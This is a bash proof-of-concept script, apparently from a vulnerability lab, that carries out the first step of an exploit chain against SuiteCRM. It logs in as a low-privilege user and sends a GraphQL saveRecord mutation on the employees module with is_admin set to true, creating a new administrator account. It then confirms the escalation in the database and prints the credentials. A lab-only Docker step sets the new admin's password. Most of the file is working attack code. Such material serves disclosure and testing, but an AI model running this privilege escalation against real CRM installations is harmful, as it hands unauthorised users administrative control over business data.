#!/usr/bin/env bash
# Step 1 of the chain — low-privilege GraphQL saveRecord(employees) -> is_admin=1.
#
# Precondition: a valid low-privilege account (default `auditor8`).
# Result: a new row in `users` with is_admin=1, verified against the database.
#
# After this script the new admin has NO known password unless you run the
# lab helper below (which needs DB access — not an attacker capability).
set -euo pipefail
# shellcheck source=lib.sh
source "$(dirname "$0")/lib.sh"

NEW_USER="${NEW_USER:-poc_admin_$(date +%s)}"
NEW_PASS="${NEW_PASS:-PoC-Admin@1234567890!}"
export NEW_USER NEW_PASS

CJ=$(mktemp)
trap 'rm -f "$CJ"' EXIT

symfony_login "$CJ" "$LOW_USER" "$LOW_PASS"

# Fall back to a legacy session if the Symfony login did not stick.
if ! grep -qi 'login_success\|SUITECRM' "$CJ" 2>/dev/null; then
  curl -s -c "$CJ" -b "$CJ" -X POST "$SUITECRM_BASE/legacy/index.php" \
    -d "module=Users&action=Authenticate&user_name=${LOW_USER}&username_password=${LOW_PASS}&Login=Login" >/dev/null
fi

XSRF=$(xsrf_of "$CJ")

MUT='mutation($input:saveRecordInput!){saveRecord(input:$input){record{id attributes}}}'
RESP=$(curl -s -X POST -b "$CJ" -H "X-XSRF-TOKEN: $XSRF" -H 'Content-Type: application/json' \
  "$SUITECRM_BASE/api/graphql" \
  -d "{\"query\":\"$MUT\",\"variables\":{\"input\":{\"module\":\"employees\",\"attributes\":{\"user_name\":\"$NEW_USER\",\"first_name\":\"PoC\",\"last_name\":\"Admin\",\"is_admin\":true,\"status\":\"Active\",\"employee_status\":\"Active\"}}}}")

echo "$RESP" | python3 -c '
import sys, json
d = json.load(sys.stdin)
if d.get("errors"):
    print("FAIL graphql:", d["errors"]); sys.exit(1)
attrs = d["data"]["saveRecord"]["record"]["attributes"]
print("graphql is_admin=", attrs.get("is_admin"))
'

IS_ADMIN=$(maria "SELECT is_admin FROM users WHERE user_name='$NEW_USER' AND deleted=0 ORDER BY date_entered DESC LIMIT 1;")
echo "db is_admin=$IS_ADMIN user=$NEW_USER"
[ "$IS_ADMIN" = "1" ] || { echo "FAIL: expected is_admin=1"; exit 1; }

# --- LAB-ONLY: give the new admin a known password via DB-side helper ------
# A remote attacker cannot do this. It exists only so the demo can continue.
docker compose -f "$LAB_COMPOSE" cp "$REPO_ROOT/scripts/set-user-password.php" \
  suitecrm:/tmp/set-user-password.php >/dev/null
docker compose -f "$LAB_COMPOSE" exec -T suitecrm php /tmp/set-user-password.php \
  "$NEW_USER" "$NEW_PASS" >/dev/null

echo "credentials: $NEW_USER / $NEW_PASS"
